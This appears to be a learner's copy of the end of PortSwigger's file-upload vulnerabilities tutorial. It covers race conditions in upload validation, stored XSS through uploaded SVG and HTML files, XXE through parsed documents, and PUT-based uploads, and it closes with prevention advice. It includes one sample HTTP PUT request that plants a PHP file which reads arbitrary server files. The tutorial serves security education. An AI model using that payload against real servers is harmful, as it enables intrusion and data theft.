Modern frameworks are more battle-hardened against these kinds of attacks. They generally don't upload files directly to their intended destination on the filesystem. Instead, they take precautions like uploading to a temporary, sandboxed directory first and randomizing the name to avoid overwriting existing files. They then perform validation on this temporary file and only transfer it to its destination once it is deemend safe to do so.

That said, developers sometimes implement their own processing of file uploads independently of any framework. Not only is this fairly complex to do well, it can also introduce dangerous race conditions that enable an attacker to completely bypass even the most robust validation.

## Exploiting file upload race conditions - Continued

For example, some websites upload the file directly to the main filesystem and then remove it again if it doesn't pass validation. This kind of behavior is typical in websites that rely on anti-virus software and the like to check for malware. This may only take a few miliseconds, but for the short time that the file exist on the server, the attacker can potentially still execute it.

These vulnerabilities are often extremely subtle, making them dificult to detect during blackbox testing unless you can find a way to leak the relevant source code.

### Race conditions in URL-based file uploads

Similar race conditions can occur in functions that allow you to upload a file by providing a URL. In this case, the server has to fetch the file over the internet and create a local copy before it can perform any validation.

As the file is loaded using HTTP, developers are unable to use their framework's built-in mechanisms for securely validating files. Instead, they may manually create their own processes for temporaily storing and validating the file, which may not be quite as secure.

### Race conditions in URL-based file uploads - Continued

For example, if the file loaded into a temporary directory with a randomized name, in theory, it should be impossible for an attacker to exploit any race conditions. If they don't know the name of the directory, they will be unable to request the file in order to trigger its execution. On the other hand, if the randomized directory name is generated using pseudo-random functions like PHP's `uniqid()`, it can potentially be brute-forced.

To make attacks like this easier, you can try to extend the amount of time taken to process the file, thereby lengthening the windows for brute-forcing the directory name. One way of doing this is by uploading a larger file. If it is processed in chunks, you can potentially take advantage of this by creating a malicious file with the payload at the start, followed by a large number of arbitrary padding bytes.

## Exploiting file upload vulnerabilities without remote code execution

In the examples we've looked at so far, we've been able to upload server-side scripts for remote code execution. This is the most serios consequence of an insecure file upload function, but these vulnerabilities can still be exploited in other ways.

### Uploading malicious client-side scripts

Although you might not be able to execute scripts on the server, you may still be able to upload scripts for client-side attacks. For example, if you can upload HTML files or SVG images, you can potentially use `<script>` tags to create stored XSS payloads.

If the uploaded file then appears on a page that is visited by other users, their browser will execute the script when it tries to render the page. Note that due to same-origin policy restrictions, these kinds of attacks will only work if the uploaded file is served from the same origin to which you upload it.

### Exploiting vulnerabilities in the parsing of uploaded files

If the uploaded file seems to be both stored and server securely, the last resort is to try exploiting vulnerabilities specific to the parcing or processing of different file formats. For example, you know that the server parses XML-based files, such as Microsoft Office `.doc` or `.xls` files, this may be a potentially vector for XXE injection attacks.

## Uploading files using PUT

It's worth noting that some web servers may be configured to support `PUT` request. If appropriate defenses aren't in place, this can provide an alternative means of uploading malicious files, even when an upload function isn't availabe via the web interface.

```
PUT /images/exploit.php HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-httpd-php
Content-Length: 49

<?php echo file_get_contents('/path/to/file');?>
```

>Tip: you can try sending `OPTIONS` requests to different endpoints to test any that advertise support for the `PUT` method.

## How to prevent file upload vulnerabilities

Allowing users to upload files is commonplace and doens't have to be dangerous as long as you take the right precations. In general, the most effective way to protect your own websites from these vulnerabilities is to implement all of the following practices:

- Check the file extension against a whitelist of permitted extensions rather than a blacklist of prohibited ones. It's much easier to guess which extensions you might want to allow than it is to guess which ones an attacker might try to upload.
- Make sure the filename doesn't contain any substrings that may be interpreted as a directory or a traversal sequence (`../`).
- Rename uploaded files to avoid collisions that may cause existing files to be overwritten.
- As much as possible, use an established framework for preprocessing file uploads rather than attempting to write your own validation mechanisms.

## Well done! You've completed File Upload.

**File Upload**

This learning path covers file upload vulnerabilities — from unrestricted uploads and flawed validation to webshell RCE, path traversal, blacklist bypass, polyglot, and race conditions — plus how to prevent them.

[PortSwigger – File Upload Learning Path](https://portswigger.net/web-security/file-upload)

**Status:** Completed ✓